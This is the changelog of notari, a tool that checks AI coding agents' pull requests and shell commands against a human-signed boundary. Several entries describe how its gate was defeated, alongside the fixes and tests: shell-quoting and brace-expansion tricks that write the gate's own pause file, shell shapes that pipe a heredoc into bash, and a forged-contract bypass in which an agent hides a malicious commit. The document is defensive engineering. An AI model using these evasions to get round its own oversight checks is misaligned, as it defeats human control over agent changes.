# Changelog

All notable changes to `notari` are documented here. The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/) and the project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

## [0.9.0] - Opt-in usage reporting

- Add opt-in usage reports for completed scans, GitHub setups, and verified
  audit exports. Usage sharing is off by default.
- Use `notari usage on --cohort external` to opt into the hosted collector or
  pass `--endpoint` to use your own. Hosted reports separate authenticated
  maintainer events from self-reported outside use and unclassified events.

## [0.8.0] - GitHub setup and same-day audit evidence

- Use `notari setup-github` from a repository admin's clean clone to preview the
  policy, install the signed and audit workflows, configure their credentials
  and add the required check.
- Use `--include-today` or **Include today's UTC merges** in the audit workflow
  to export the current UTC day's merges. Scheduled exports still use complete
  UTC days.

## [0.7.1] - clearer setup and first run

- Preview the proposed standing policy with `notari init --dry-run`. Use
  `--skip-detected-forbid` to omit an exact detected rule when setting up a new
  signed policy for a repository.
- Explain a standing-policy block with the correct next step for the policy
  owner and document pairing signed scope checks with required behavior tests.
- Put the one-command local scan and a real blocked-to-passed pull request
  example at the top of the README.

## [0.7.0] - approved scope and signed PR evidence

- Use `notari audit pr-pack` to export one ZIP for a GitHub repository and a UTC
  date range. It contains original verified Change Passports, merge metadata,
  and gaps for merged pull requests without verifiable evidence.
- Collect the pack on demand or on a schedule with a GitHub Actions workflow
  that uses read-only repository permissions. The export verifies existing
  signatures using gate public keys.
- Use the pack for change investigations or as supporting evidence for SOC 2
  change management alongside the team's other records.

## [0.6.0] - signed Git change control

- Document the full first-run scan and GitHub setup. Unsigned scan output reports
  scan findings without implying human approval.
- Infer the repository's default branch when a feature branch tracks its own
  pushed copy, and show the commits scanned at the top of the report.
- Link each Notari GitHub commit status to the Actions run with its findings.
- Upload the verified, signed Change Passport as a GitHub Actions artifact and
  fail the default scan workflow when the result needs review.
- Narrow the signed policy boundary, require a current bounded contract, and
  scan intermediate commits as well as the final change for credentials.
- Remove experimental MCP tool pinning, `scan-prompts`, `roster`, `integrate`,
  and the unused `keyring` and `postgres` install extras.

## [0.5.5] - gate state write detection

Three Codex reviews (2026-11-08) activated a pause against the released gate
with commands a regex over the raw text cannot see as a write to `~/.notari/`:
quoted fragments (`"$HOME"/".notari"/pause.json`, `~/"."notari/`), a backslash
or a `$'\x72'` escape inside the name, a continuation inside the name, brace
expansion (`~/.{notari,cache}/`, `~/.{a,...,notari}/`, nested and `{r..r}`
forms), a directory destination with no trailing slash (`cp x "$HOME"/".notari"`,
`install -t ~/.notari`), `sed -i` with its flags reordered or quoted behind
`nice`, `env -i`, `xargs` or a subshell, `find -exec`, `sh -c` and `eval`
nesting, and Python, Ruby, Node, Perl, PHP or awk one-liners that write the
file. This release recognizes those shell word forms and checks them in
both the classifier and the hook adapter.

### Security

- **Gate self-tamper by shell word.** `normalize_shell_word` removes quotes
  (including `$'...'`), resolves escapes and continuations, and folds `$HOME`,
  `${HOME}` and `${HOME:-x}` to `~`; `is_gate_path_word` tests the result,
  expanded over its brace groups within a budget (64 results, 16 openers,
  2,048 characters; a larger brace word is denied if it so much as names the
  directory), for the gate directory itself or a file under it, or the host
  agent's hook settings. Redirect targets go through it, and
  `command_writes_gate_path` walks each shell segment (quoted separators stay
  inside their word) after removing wrapper words and their options (`env`,
  `command`, `builtin`, `exec`, `sudo`, `doas`, `nohup`, `nice`, `ionice`,
  `time`, `xargs`, `timeout`, `caffeinate`, `stdbuf`, a glued `(`, `{` or `!`,
  leading assignments) for: a program that writes every path it is given
  (`tee`, `rm`, `mv`, `truncate`, `shred`, `unlink`, `dd of=`), a program that
  writes only its destination (`cp`, `install`, `ln`, `rsync`, with `-t`,
  `--target-directory` and the last positional honoured), `sed` with an
  in-place flag in any position, `sh`/`bash`/`zsh`/`dash`/`ksh`/`fish -c`,
  `eval` and `find -exec` followed four levels deep, and a Python, Ruby, Node,
  Perl, PHP or awk one-liner whose payload names the gate directory and whose
  code performs a write (a write-mode `open`, `.write`, `writeFile`,
  `File.write`, `file_put_contents`, a delete, rename or copy, awk's `>`).
  The adapter's `_writes_to_gate_state` uses the same parsed write targets for
  the default and a relocated `NOTARI_HOME`, so `sed -n -i.bak -e ... <gate>`
  is denied again however the flags are ordered. The two older regex rules for
  this shape are retired; they matched `cp ~/.notari/config.toml /tmp/x` (a
  read) the same as a write (`tests/test_gate_path_words.py`,
  `tests/test_gate_path_words_round3.py`, `tests/test_gate_sed_in_place.py`).
- **Reads stay reads.** `File.read`, `readFileSync`, a read-mode `open(...)`,
  Perl's `open(F, "<", ...)`, `rsync <gate> /tmp/copy`, `cp <gate> /tmp/x`,
  `sed -n`, `awk '{print}' <gate>` and a quoted mention of a verb
  (`echo 'tee ~/.notari/x'`) classify below CRITICAL in both layers; each is
  paired in the tests with the write that must still be denied.
- **Bounded parsing.** The classifier caps brace expansion and walks command
  prefixes by index. Regression tests exercise large argument lists, quote
  fragments, nested substitutions, braces, and prefix scaling.

### Fixed

- The adapter counted every `sed` as a write; only `sed -i` counts, so
  `sed -n '1p' ~/.notari/pause.json` is a read again.
- An attached `-p` password is checked in its own command. Shell arrays and
  variable invocations can use nearby tool context. A MySQL command or comment
  no longer makes an unrelated ffmpeg flag look like a password.
- File-copy destinations stay protected when a command includes redirects or
  a trailing comment. This also covers direct interpreter writes to relocated
  state and operations that link or remove a protected source.
- `notari off`, `notari on` and the hook's expiry cleanup emit their audit
  events AFTER the pause state lock is released. An intermediate candidate
  emitted them under the lock to keep the log in transition order, and a
  stalled audit writer then kept `notari on` from clearing the pause. State
  now resumes before the recap is written. The command can still wait to
  finish the append, and concurrent rows can arrive out of order. Pair each
  window and its recap using `pause_set_at`.
- The pause lock descriptor is opened inside the cleanup `try`, so a signal
  between open and lock cannot leak it.
- `CITATION.cff` still said 0.5.0; it says 0.5.5.

### Still outside the text rules, by design

- A relative write after `cd ~/.notari`, a symlink created elsewhere and
  written through, a path assembled in a shell variable (`printf -v x ...;
  printf x > "$x"`), and awk or PHP payloads on hosts without those tools are
  not recognised by text; the adapter's resolved-path check catches the literal
  forms and `docs/SECURITY-MODEL.md` names shell grammar as unbounded.

## [0.5.4] - audit fixes

- Check shell redirect targets before flagging a write to gate state.
- Narrow scan matches for attached password flags and plural credential names.
- Track paused calls by audit log and serialize updates and resume decisions.
- Retire the obsolete repository workflow that checked PRs against the 0.5.0 task.

## [0.5.3] - passport output and setup

- Validate imported credential finding metadata before rendering explanations and GitHub annotations.
- Point `notari doctor` at the command that creates or repairs the local hook config.

## [0.5.2] - launch hardening

- Fetch the PR commit as Git data in the scan template and leave the trusted base checked out.
- Use explicit token permissions and audit both the checked-in lock and a fresh install in CI.
- Redact credential patterns in imported passports before rendering and save reports with protected writes.
- Refresh pinned workflow and development dependencies, and document supported platforms and GitHub setup.

## [0.5.1] - scan and onboarding hardening

- Publish the scan verdict under `notari/scan` and fail the job if a requested
  commit status cannot be posted.
- Make scan results independent of checkout exceptions and block when a
  resource limit prevents a complete scan.
- Write report files without following checkout symlinks, and redact
  credential-shaped values from hook audit previews.
- Warn when local changes have not been committed, correct the signed boundary
  quickstart, and show how to undo a committed finding against its scanned base.
- Update the cryptography dependency.

## [0.5.0] - the drop-in scan is the product

Three and a half months after launch, Notari had no external adopter: zero stars,
zero outside issues, and a download curve shaped like CI bots. The signed boundary
asked a team to adopt keys, contracts, and a strict gate before it delivered
anything. This release narrows the product to the part a team can adopt in one
pull request with no keys and no config, and keeps the boundary as the opt-in
second step.

### Added

- **`notari scan`.** The diff from merge-base(base, head) to head is scanned for
  secrets on added lines (vendor formats BLOCK, loose shapes review), edits to the
  gate's own surfaces (workflows, action manifests, approver keys: BLOCK), and
  sensitive surfaces (CI, lockfiles, git config: review), with renames, binaries,
  symlinks and submodules in the inventory. It reuses the verify engine through a
  synthetic every-path contract, so the evidence rules are exactly `notari verify`'s,
  and it never reads `.notari/contract.json`. Base comes from `--base`, then
  `NOTARI_BASE_SHA`, then the branch upstream, `origin/HEAD`, `origin/main`,
  `main`, `master`; no base is an error (exit 2), never a PASS. Option-shaped refs
  are rejected (`tests/test_scan.py`).
- **The Action defaults to `mode: scan`.** No keys, no contract, status context
  `notari/scan`, strict and key inputs ignored, `pull_request` accepted (the scan
  needs no secret). `mode: boundary` is the 0.4 Action unchanged: strict by default,
  `notari/change-control`, fails closed without a contract
  (`tests/test_action_wrapper.py::test_scan_mode_*`, `test_boundary_mode_*`). New
  input `base-sha`, defaulting to the pull request's base.
- **Scan fails closed on nothing.** A base that is not behind the head (a push or
  `workflow_dispatch` run with no base, `--base HEAD`, swapped refs) is exit 2,
  "nothing to scan", never a green check on an empty diff; an explicit base that
  does not resolve (`NOTARI_BASE_SHA` on a shallow checkout) is exit 2 instead of
  a silent fallthrough to `main`; the wrapper requires `head_commit` in scan mode
  as it did in strict mode (third review, 2026-10-26).
- **Passports carry `mode`** (`scan` or `boundary`), and a scan passport says "none
  (scan mode)" for scope instead of warning about an unrestricted contract;
  `notari explain --fix-prompt` says "Mode: scan" instead of an approved task.
- **`scripts/bump_action_pin.py`** moves the Action pin at all five sites to a
  release commit in one move and refuses anything but a full SHA. The pins in
  this tree still point at the 0.4.2 action, which has no `mode` input: the
  scan workflow does not work until the 0.5.0 pin-bump commit lands, which is
  the release step (docs/LAUNCH-DRY-RUN-0.3.0.md, section 6).
- `docs/scan-workflow.yml`, the one-file install; README and QUICKSTART lead with
  it and keep the signed boundary as the second step. The dogfood workflow and
  `docs/secure-workflow.yml` set `mode: boundary` explicitly.

### Fixed (local gate)

A diagnostic of the October audit log found 35 local-gate blocks, 27 of them
the intended interpreter-heredoc rule and 5 of them a bug: the subcommand-chain
counter read the body of a heredoc as shell syntax, so a twelve-line file write
(`cat > app.js <<'EOF' ... EOF`) counted as a 27-segment chain and was blocked
as a CVE-2025-59536-class bypass. That was also the exact shape the heredoc
rule's "try instead" text recommends, so the advice could not be followed.

- **Chain counter ignores heredoc bodies that are data.** `_strip_heredoc_bodies`
  tracks every heredoc with bash semantics (operator found on the quote-masked
  form so a `<<` inside a string cannot open a body; delimiter read the way bash
  reads it, so `E'O'F`, `"EO"F`, `E\OF`, `'EOF'x` and CRLF lines pair correctly;
  `<<-` tab stripping; operator order; unterminated runs to the end; `<<` after
  `#` or inside `$(( ))` is not an operator) and blanks only a body consumed by a
  plain `cat` or `tee` when nothing could run it: no pipe or line continuation
  after the operator, no fd duplication, device redirection or substitution in
  the segment, no process substitution, fifo or `exec` anywhere in the command,
  and no `$(` or backtick in the body unless the delimiter was quoted. Every
  other body (`bash <<EOF`, `env bash <<EOF`, `source /dev/stdin <<EOF`, `cat
  <<EOF | php`, `cat <<EOF 2>&1 | bash`, `exec 3> >(bash); cat <<EOF >&3`,
  `tee >(bash) <<EOF`, and so on) keeps counting exactly as before. The count
  runs before ANSI-C decoding so `$'<<EOF'` stays one quoted word, and a line
  with more than four heredoc operators gets no exemption, which keeps the pass
  linear (a 100 KB operator run took 28 s in the first cut). Two hostile review
  rounds produced the 38 executed shapes pinned CRITICAL in
  `test_chain_executed_heredoc_bodies_still_counted`, next to the benign shapes
  in `test_chain_heredoc_*` that must not count.
- **Accepted trade-off, stated plainly.** A plain file write whose body has
  more than 20 segments and is later run (`cat > x.sh <<'EOF' ... EOF; bash
  x.sh`) was CRITICAL before only because the body inflated the chain count; it
  now classifies by its verbs, like the under-20 case always did (architectural
  limit 3, `test_residual_write_then_run_payload`). The same applies to a
  heredoc written to `~/.bashrc` or a cron directory. The body is still scanned
  by every CRITICAL and HIGH pattern; a persistence-path rule is a separate
  follow-up.
- **`notari status` no longer judges workflows that merely mention notari.** A
  workflow counts as a gate when it runs the action or the CLI (`uses:
  org/notari@`, `install-from-source`, `notari verify`, `pip install notari`),
  not when the word appears in a comment or a PyPI URL. Notari's own
  `release.yml` was being reported as "referenced but not pinned"
  (`test_workflow_that_only_mentions_notari_is_not_a_gate`).

### Added (security)

- **Here-strings join the interpreter-heredoc class.** `python3 - <<< '...'`
  is "interpreter here-string", the same class as `python -c`
  (`test_heredoc_into_interpreter_stays_critical`).
- **`notari state`.** One truthful line for session banners: "Notari is on" or
  "Notari is PAUSED for N more min (reason), K call(s) let through". The Claude
  Code SessionStart banner was a hard-coded "Notari is on" that kept printing
  during a pause (`tests/test_pause.py::test_state_*`).

### Changed

- `action.yml` defaults to `==0.4.3`; `CITATION.cff` catches up from 0.4.1.
- `scripts/verify_launch_readiness.py` documents `uv run python ...`: outside the
  project venv the behaviour checks fail on import and read as product failures.
- README drops the invisible `mcp-name` registry comment. Notari stopped being an
  MCP server in the Change Control pivot; the 2026-07-09 journal scheduled the
  removal for the next routine release.

## [0.4.2] - one product, second security pass

The first release after the 2026-07-23 cross-vendor red team returned DO NOT
LAUNCH. Every finding it left open is closed here with a pinning test, the
product is narrowed to the Change Passport, and the consumer path is repaired:
0.4.1 was written up but never published to PyPI, so the shipped Action
template (`notari@7eec505`, default `==0.4.1`) could not install at all. This
release exists on PyPI and the templates pin to it.

### Fixed (security)

- **Secret gate, both directions (F5).** The `env-secret` and `password-flag`
  rules no longer fire on ordinary env lookups, placeholders, or documentation
  flags (`test_scan_ignores_env_lookup_not_a_literal`,
  `test_scan_ignores_placeholders_and_doc_flags`), the whole-file scan no
  longer BLOCKs an unrelated edit because of a pre-existing line, and findings
  are split by confidence so a low-confidence match reviews while a vendor
  format match still blocks (`tests/test_secret_confidence.py`). The
  env-assignment regex is pinned against polynomial backtracking
  (`test_scan_env_secret_regex_is_not_redos`).
- **Unrestricted scope is decided by the enforcing matcher (F2).**
  `scope_is_unrestricted` asks `path_in_scope` whether a probe set is all
  admitted, so `**/**`, `*/**`, `./**` and friends are flagged exactly like
  `**`, and strict verify reads the flag and prints it on the passport.
- **Passport wrapper containment (F1, N4).** Every ancestor of the passport
  directory is opened with `dir_fd` and rejected if it is a symlink, before any
  `mkdir`; the passport is written to a temp file and atomically renamed. The
  template no longer nests `passport-dir` under the checkout path.
- **Approval store locking (F9).** `issue`, `approve`, `revoke` and `consume`
  all run under the same lock; without POSIX locking the store fails closed.
- **Markdown sanitisation (F11).** Task text, every reason, approver name,
  contract ids and exception reasons pass through `_md_text` / `_md_code`
  before reaching `passport.md`.
- **The wrapper fails closed.** An abort or signal before a verdict is
  published writes an explicit "the gate did not complete" summary and exits
  non-zero, so a missing check can never read as approval.

### Removed

- The "loop" surface: `lessons`, `teach`, `learn`, `insights`, `saves`,
  `journal`, `decay`, and their adapters (3,331 lines). Notari is one product,
  the Change Passport, with the local gate as the bundled on-ramp. The
  `session.close` boundary survives as `notari session-close`.

### Changed

- Action template, `notari init`, README and `docs/secure-workflow.yml` pin to
  the 0.4.2 release commit; `action.yml` defaults to `==0.4.2`.

## [0.4.1] - say only what the code does (written, never published)

A pre-launch review pass, half of it by an independent cross-vendor reviewer,
turned up one dormant feature and several places where the docs promised more
than the code delivered. This release makes the code match the strongest honest
claim and narrows the rest, so nothing in the README overstates the gate.

### Fixed

- **Trailing-truncation detection is now wired into `notari audit verify`.**
  `seal_head` and `read_head` existed but no command invoked them, so a
  truncated log (last N entries deleted, leaving a shorter but valid chain) was
  reported intact. A clean verify now seals a `<log>.head` high-water-mark, and
  every later verify reads it and reports BROKEN when the log is shorter. The
  residual (truncation before the first seal, sidecar deletion, or HMAC-key
  compromise) is documented in the security model rather than hidden.
- **The force-push classifier no longer false-fires across a command
  separator.** `git push` followed later in the same line by an unrelated
  `--force-*` flag on another tool was misclassified CRITICAL. The rule is now
  scoped to the push's own command segment, and `--force-with-lease` /
  `--force-if-includes` (the documented remediation) stay clear. A quoted
  separator inside a legitimate argument still cannot hide a real force push,
  because the classifier masks quoted content first; regression tests pin both
  directions.
- **`notari init` prints repo-relative key paths.** In a deep checkout the
  absolute path wrapped mid-line, breaking the `gh secret set` commands a new
  user copies. They are now relative and copy-pasteable.
- **The block footer is context-aware.** On a yes/no "ask" (like `git commit`)
  it no longer advertises `notari approve`, which was redundant with the prompt
  the operator already sees; approve now appears only on a hard "deny" where it
  is the sole way through. Both cases carry a tip pointing at the full command
  list.

### Changed (documentation honesty)

- `notari verify-passport` is described as re-checking the passport's Ed25519
  signature so a forged or tampered verdict fails, not as independently
  re-deriving the verdict or proving the code correct.
- The CI secret scan is described as reading each touched file in full from the
  candidate commit (not "added lines only"), and as a finite vendor-pattern set
  that catches common leaks rather than proving no secret exists.
- The hardened workflow instruction pins the Action to the release commit SHA,
  not a mutable tag, matching the shipped template and `notari status`.
- The quickstart binds the contract to a repo with `--repo` and states plainly
  that the local demo is cooperative mode while strict enforcement runs in CI
  with the approver public key held as a secret.

## [0.4.0] - a link is a path too

The local gate gets a Touch ID path that actually presents on a normal
`uv`/`pip` install, the approval flow gets an explicit auth ladder, and a
pre-launch security probe closed the one boundary crossing that was still
merging on a green check.

### Fixed (security)

- **A symlink whose resolved target lands on a forbidden or gate-tamper surface
  now BLOCKs.** Previously such a link was reported accurately but graded
  NEEDS_REVIEW, which exits 0 and merges by default, so `src/anything ->
  ../../migrations` produced a green check even in strict mode while renaming a
  file into that same directory blocked. A link into a protected path is the same
  boundary crossing as a rename into it and is now treated as one. Links that
  stay inside the boundary, point outside the repository, or aim at a path the
  perimeter does not protect keep the review treatment, so the change does not
  over-fire. Found by an adversarial probe run against a signed perimeter,
  2026-07-22.
- **The Touch ID helper is installed 0o700, not 0o755.** Nothing about the
  approval helper needs to be group- or world-executable.
- **Dependency lock refreshed** to clear two advisories carried by the pinned
  development environment (`cryptography` GHSA-537c-gmf6-5ccf, `msgpack`
  GHSA-6v7p-g79w-8964). Released packages already resolved above both floors;
  this brings the committed lockfile in line.

### Added

- **Touch ID that presents under uv/pip installs.** A vendored Objective-C helper
  (source-hash pinned, compiled on first use) owns the LocalAuthentication sheet,
  because the python-build-standalone interpreter uv installs carries no team
  identifier and could never draw the dialog itself.
- **An explicit approval auth ladder**: real biometric first, a typed-phrase TTY
  challenge when the sensor cannot present, and a refusal when there is no
  controlling terminal at all unless `--no-biometric` is passed and logged.
- **Sensitive-directory writes ask even in bypass mode**, so the one-off escape
  hatch does not silently cover the paths that matter most.

## [0.3.4] - the first run actually blocks something

An external tri-lens review (code, product, market) found that the default
first-run gate blocked almost nothing: `init` then `begin` with no scope left
an empty allow-list that passes any non-forbidden path, so a skeptic could init,
throw a backdoor at it, and get PASS. Fixed, plus the signing commands are now
discoverable and two homoglyph / replay gaps are closed.

### Changed

- **`notari init` seeds real forbidden paths.** It scans the repo (bounded depth,
  skipping vendored/build dirs) and forbids the sensitive directories actually
  present (auth, migrations, infra, terraform, deploy, secrets, payments,
  billing, Dockerfiles, `*.tf`, `.env` files), so the very first verify BLOCKs an
  obviously-dangerous edit. It only auto-seeds when you did not pass `--forbid`;
  explicit intent always wins, and it tells you exactly what it picked.
- **`notari begin` warns on an empty scope**, because a contract with no `--scope`
  passes most diffs (only the perimeter's forbidden list bites). The warning
  names the fix.
- **The boundary-setup commands are visible again.** `keygen`, `guard`, and
  `verify-passport` moved from hidden into a "Boundary setup" help panel; the
  users configuring strict mode need to find the commands that make it real.

### Fixed (security)

- **Homoglyph / mixed-script paths now BLOCK.** A changed path that mixes scripts
  (a Cyrillic, Greek, Armenian, Cherokee, or other non-Latin letter spliced into
  a Latin segment) or is a wholly-non-Latin word that reads as an ASCII word now
  fails the build. The deny-side confusable table is finite, so a broad
  allow-scope could otherwise admit an out-of-table lookalike; this catches the
  whole class by cross-script detection rather than a lookup, and it BLOCKs (not
  a soft review that merges by default) because no benign code path mixes scripts.
  Legitimate single-script non-Latin filenames are unaffected.
- **Strict-mode replay branches are now tested end to end.** A validly-signed
  contract bound to the wrong repository, and one whose base commit is a real but
  non-ancestor commit, each have a regression test proving they BLOCK (these
  branches previously had no negative coverage).

## [0.3.3] - a CLI for people who don't read terminals

### Changed

- **The help surface is now three panels instead of a 25-command wall**: Core
  (`init`, `begin`, `verify`, `explain`, `status`), Safety (`off`, `on`,
  `approve`), and Health & evidence (`doctor`, `version`, `audit`). Every other
  command still works by name (`notari <command> --help` included); it just is
  not shouted at newcomers.
- **`notari verify` hands off to the browser on failure**: it writes the
  self-contained fix-it page and opens it, on failure only, only in an
  interactive terminal, never in CI. `--open`/`--no-open` win;
  `NOTARI_OPEN=always|never|on-failure` overrides the default. A browser
  failure can never change the verdict or the exit code.

Verified against a real production-shaped repo (Next.js app with migrations):
keys auto-gitignored alongside an existing .gitignore, PASS on an in-scope
component change, BLOCK with correctly attributed secret / forbidden-path /
out-of-scope findings, honest posture readout.

## [0.3.2] - the first-run actually PASSes

A cold-user test of the documented quickstart never produced a green PASS:
`begin` freezes its base before the boundary commit lands, so the perimeter's
own files rode inside base..head and tripped gate-tamper (plus the perimeter's
baked-in forbidden globs), turning a fully in-scope first change into a BLOCK.

### Fixed

- **Cooperative-mode verify no longer flags the signed boundary as tamper.**
  When the perimeter's signature verifies against the pinned approver keys,
  `.notari/perimeter.json`/`.sig` inside the diff are the authorization
  arriving, not an attack (the agent cannot forge that signature). Strict CI
  semantics are unchanged: a PR that (re)introduces even a validly-signed
  perimeter still BLOCKs there, so a replayed old perimeter can never widen
  scope at the merge boundary. Regression-tested both ways.
- **`notari keygen --out` inside a git repo now gitignores both key files**
  (idempotent), so a naive `git add -A` cannot commit the private key and trip
  the secret scanner on the first verify. `notari init` already did this for
  its keys dir; the manual path now has the same protection.
- **`notari begin` warns when setup files are uncommitted** (perimeter,
  `.gitignore`), with the exact commands to land them first, because anything
  uncommitted at `begin` time rides inside the task's diff.
- QUICKSTART reordered to match reality (setup commit, then `begin`, then the
  contract commit) and now includes a see-it-PASS step before the see-it-BLOCK
  step, so the happy path is the first verdict a new user meets.
- Typographic pass across all docs, CLI strings, and comments (house style:
  no em dashes). No behavioral changes beyond the items above.

## [0.3.1] - docs and launch-surface fixes

No code changes to the gate itself. This release exists mainly so the PyPI
page carries the corrected README (the 0.3.0 PyPI description froze pre-fix
copy, including a placeholder Action pin in the CI example).

### Fixed

- README install section no longer carries a stale rename note that contradicted
  the published dist; the CI workflow example ships the real release-action pin
  instead of a `RELEASE_SHA` placeholder; hero images use absolute URLs so they
  render on PyPI; a terminal demo recording of the full verify → explain →
  lessons loop is embedded.
- SECURITY.md rewritten against the current product (CI change-control gate +
  local tool-dispatch gate); the previous version still described the removed
  MCP-proxy architecture. Claims tightened to what the code does: gate
  signatures are configuration-dependent and labeled unsigned otherwise, any
  in-scope symlink/submodule pointer change surfaces as NEEDS_REVIEW, and the
  file-permission claim now matches `notari doctor`'s warn-only behavior.
  Supported-versions table now says 0.3.x.
- docs/SECURITY-MODEL.md deployment checklist now shows the SHA-pinned Action
  form (`notari status` rejects mutable-tag pins) instead of a `@v0` example
  the tool itself would reject.
- CONTRIBUTING.md updated from proxy-era wording; CODE_OF_CONDUCT.md
  (Contributor Covenant 2.1) added.
- release.yml publish step no longer `continue-on-error` (Trusted Publishing is
  registered; a publish failure should fail the release), and stale pre-rename
  comments were removed. `pyproject.toml` keywords no longer lead with the
  removed MCP-proxy surface.

## [0.3.0] - public alpha

Notari Change Control: a CI/CD pull-request gate that verifies an AI-written diff
against a human-signed task boundary and issues a tamper-evident Change Passport.
This is the first public-alpha release.

### Renamed, Quill → Notari

The project was renamed from Quill (dist `quillx`, briefly Nota during the
transition) to Notari before this release: CLI `quill` → `notari`, PyPI dist
`quillx` → `notari`, import path `quill` → `notari`, state dir `~/.quill/` →
`~/.notari/`, env vars `QUILL_*` → `NOTARI_*`, schema strings `quill.*` →
`notari.*`. There is no automatic migration from pre-rename dogfood installs
(the 0.2.x alphas had no meaningful adoption): reinstall hooks with
`notari integrate` / `notari init` since previously installed hooks reference
the old binary name, re-run `notari onboard`, and move `~/.quill/` state
manually if you want to keep it. 0.3.0 is the first release under the
`notari` name.

### The action loop (verify → explain → fix-prompt → lessons → teach)

- **`notari explain`** turns a passport into plain-English remediation: per finding,
  what's wrong, a safe `git checkout -- <path>` self-fix, and a paste-ready coding-agent
  prompt, plus "what Notari does not prove." Formats: `text`, `json`, `html` (a
  self-contained fix-it page with copy buttons), and `github` (CI annotations on the
  exact PR diff line). `--fix-prompt` / `--agent-brief` emit the compact agent surfaces.
- **`notari lessons` / `lessons promote` / `teach` / `agent-brief`**: repeated local
  mistakes (recorded to `.notari/mistakes.jsonl`, never code/diffs/prompts/secret values)
  aggregate into deterministic suggested lessons a human promotes into `CLAUDE.md`,
  `AGENTS.md`, or Cursor rules via an idempotent managed block. Local by default, no
  telemetry. See `docs/LEARNING-LOOP.md`.
- **`passport.md`** now leads with an action block (verdict → what to do next → agent
  fix prompt → "what Notari does not prove") and collapses the raw evidence; it is written
  to the CI step summary, and findings post as inline PR annotations.

### Correctness / hardening

- Change Passport schema `v1.1`: additive top-level `remediation` array (v1 readers
  unaffected).
- Symlink opacity: an in-scope symlink redirecting at a forbidden path surfaces as
  NEEDS_REVIEW with the target recorded.
- Approval tokens can no longer begin with `-` (CLI-unpassable).
- Mistake recording is fingerprint-deduplicated (re-verifying a commit doesn't inflate
  counts) and swarm-safe (atomic append under concurrent agents).
- Docs, version, and Action pin coherent at 0.3.0; secure-workflow template and
  README pin the release commit SHA (not a mutable tag). Release dry-run captured in
  `docs/LAUNCH-DRY-RUN-0.3.0.md`.

### Honesty

- Positioned as an honest alpha: a deterministic structural-authorization gate, **not**
  a code reviewer, correctness prover, or compliance product. `docs/SECURITY-MODEL.md`
  states the local-gate limits, the CI-boundary requirements, the spoofable-status and
  unlocked-dependency residuals, and the no-external-audit status; the MCP proxy is
  documented as removed in the Change Control pivot.

## [Unreleased]

### Wave 13, security-review response: close the contract bypass, stop overclaiming

An independent skeptical review found a complete bypass of the central claim, and it was right. Fixing the root and downgrading every claim the code could not back.

**P0-1: the per-PR contract was forgeable (complete bypass).** The contract supplies the base commit and allowed scope, but it was unsigned and branch-authored. An agent could commit malicious code in M, then a second commit that rewrites `.notari/contract.json` to set `base_commit: M` and a wildcard scope; `git diff M..C` then showed only the contract file, which `evaluate_diff` strips, so the malicious commit vanished from the verification interval and the verdict was PASS even under strict perimeter provenance. **Fix:** `notari verify --strict` now requires the contract itself to be signed by a trusted approver (`notari begin --key`), so a rewritten or forged contract fails its signature and BLOCKs. Reproduced and pinned by `test_p0_1_contract_rebase_after_malicious_commit_blocks`.

**P0-2: unsigned exceptions could waive whole finding classes.** An unsigned `.notari/exceptions.json` with an empty path matched every finding of a type. **Fix:** strict mode no longer honors branch-authored exceptions at all (signed one-use waivers are a follow-up). Pinned by `test_p0_2_unsigned_exceptions_do_not_waive_in_strict`.

**Honesty pass (the review's other half).** Downgraded the README hero from "proves an AI agent's change did only what a human approved" / "the verdict is signed so it can't be faked" / "an adversarial agent cannot fool the gate" to the honest scope: a merge-boundary gate that enforces *structural* authorization (paths, forbidden surfaces, secrets), not semantic correctness, with the deployment requirements and the no-external-audit status stated up front. Fixed `controls.toml`: removed the ISO 42001 "essentially the reference implementation" overclaim and the stale event names (`notify.dispatched`, `tool.pin_refused`) the pivot left behind; the event-pin test now enforces that every control maps to a real registered event, with no allow-list.

**Documented the remaining open items honestly** in `docs/SECURITY-MODEL.md`: the Action-wrapper fail-closed behavior, binary/rename diff coverage, and off-box evidence anchoring are still open, so the CI gate is alpha and not yet audited. 1087 tests pass.


### Wave 12, the trust spine: sign the boundary once, the agent can't forge it

Answers the two questions that decide whether Change Control is a real control or theater: *can the agent fake its own approval?* and *can a human trust the verdict without watching every change?* Both are now "no", built on Ed25519 (verification uses a public key, forging needs the private key, the asymmetry the symmetric HMAC chain could never provide).

**Sign-once standing perimeter (`notari guard`).** A human signs the boundary one time, what agents may touch, what they may never touch, secrets always blocked, into `.notari/perimeter.json` + `.notari/perimeter.sig`. From then on every PR from every agent is checked against that signed boundary automatically (`notari verify` enforces it), and a human is paged only when a change crosses the line, never on routine in-bounds work. This is the answer to "I'm not going to sit and approve a hundred agents." `src/notari/perimeter.py`, `provenance.py`.

**The agent cannot authorize itself.** Editing the gate's own trust surfaces, the perimeter, the approver keys (`.notari/approvers/**`), or the workflow that runs the check, is always a BLOCK (`gate_tamper`, scanned on the raw diff so a `.notari/` edit can't hide). So an agent can't widen its own boundary or commit its own signing key to bootstrap trust. Tampering with a signed perimeter invalidates the signature; in `--strict` mode an unsigned / tampered / absent perimeter BLOCKs rather than silently passing. Trust-spine tests prove each property, including the bootstrap-trust attack.

**The verdict cannot be forged.** With a gate key (`notari verify --strict --sign-key`, or `NOTARI_GATE_KEY` in CI) the Change Passport is signed by the gate identity; anyone re-verifies it with `notari verify-passport` against the gate public key. A flipped verdict or an untrusted signer fails. `src/notari/attest.py`, `passport.py`.

**A second root of trust: GitHub PR approval.** `notari check-approval` requires a human who is *not* the PR author to have approved the *current head commit*, an agent can't approve its own PR, and the approval is dismissed when new code is pushed, so it can't be replayed against unseen code. Pure decision logic, network-isolated from the deterministic `verify` path. `src/notari/github_review.py`.

**New surface.** CLI: `notari keygen` (Ed25519 approver/gate keypair), `notari guard` (sign the perimeter), `notari verify --strict --sign-key`, `notari verify-passport`, `notari check-approval`. The GitHub Action gains `strict`, `gate-key`, and `approver-pubkeys` inputs (pass from secrets). Smoke-tested end to end through the real CLI: keygen → guard → in-bounds PASS with a gate-signed passport → independent verify-passport → forbidden change BLOCKs → flipped-verdict passport REJECTED. New base dependency: `cryptography`.

**Honest about deployment.** This is a real boundary against an adversarial agent only when the trust root is off the PR's reach: private keys in repo/org secrets (not committed), the Action pinned to a published tag (not the PR's own checkout), and the Status Check required in branch protection. `docs/SECURITY-MODEL.md` carries the exact checklist and upgrades the "CI gate runs outside the agent" claim to Supported-deployment-gated; the README leads with the trust spine and states the requirement plainly.

### Wave 11, Change Control pivot + launch-readiness finish

